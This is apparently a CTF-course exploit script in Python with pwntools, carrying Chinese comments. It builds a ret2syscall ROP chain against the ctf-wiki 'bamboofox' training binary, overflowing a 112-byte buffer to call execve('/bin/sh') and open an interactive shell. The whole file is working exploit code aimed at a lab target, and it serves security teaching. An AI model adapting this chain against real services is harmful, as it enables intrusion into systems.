#!/usr/bin/env python3
# ret2syscall
# 目标二进制：ctf-wiki/ctf-challenges
#   pwn/linux/user-mode/stackoverflow/ret2syscall/bamboofox-ret2syscall/rop
#   （静态链接，地址与课件一致）
#
# 程序里没有 system，但有 "/bin/sh" 和现成的 gadget。
# 用 gadget 布置寄存器后执行 execve("/bin/sh", NULL, NULL)：
#   eax = 11 (__NR_execve), ebx = "/bin/sh", ecx = 0, edx = 0, int 0x80
from pwn import *
import os

context.arch = 'i386'
context.log_level = 'info'

os.chdir(os.path.dirname(os.path.abspath(__file__)))   # 允许从任意目录运行
elf = ELF('./ret2syscall')

# 课件第 35/37 页、ctf-wiki 官方 exploit.py 给出的 gadget
POP_EAX         = 0x080bb196    # pop eax ; ret
POP_EDX_ECX_EBX = 0x0806eb90    # pop edx ; pop ecx ; pop ebx ; ret
INT_0x80        = 0x08049421    # int 0x80

# 自检：二进制若与课件不一致，这里会直接报错，不会给你一个假结果
for name, addr, expect in [
    ('pop eax ; ret', POP_EAX, b'\x58\xc3'),
    ('pop edx ; pop ecx ; pop ebx ; ret', POP_EDX_ECX_EBX, b'\x5a\x59\x5b\xc3'),
    ('int 0x80', INT_0x80, b'\xcd\x80'),
]:
    got = elf.read(addr, len(expect))
    assert got == expect, '%s @ %#x 字节不匹配 (%r != %r)' % (name, addr, got, expect)

binsh = next(elf.search(b'/bin/sh'))    # 0x080be408
log.info('gadget 自检通过，/bin/sh = %#x', binsh)

offset = 0x6c + 4                       # 112
payload  = b'A' * offset
payload += p32(POP_EAX) + p32(11)                          # eax = 11 (execve)
payload += p32(POP_EDX_ECX_EBX) + p32(0) + p32(0) + p32(binsh)
payload += p32(INT_0x80)                                   # execve("/bin/sh", NULL, NULL)

io = process('./ret2syscall')
io.recvuntil(b'What do you plan to do?')
io.sendline(payload)
io.interactive()
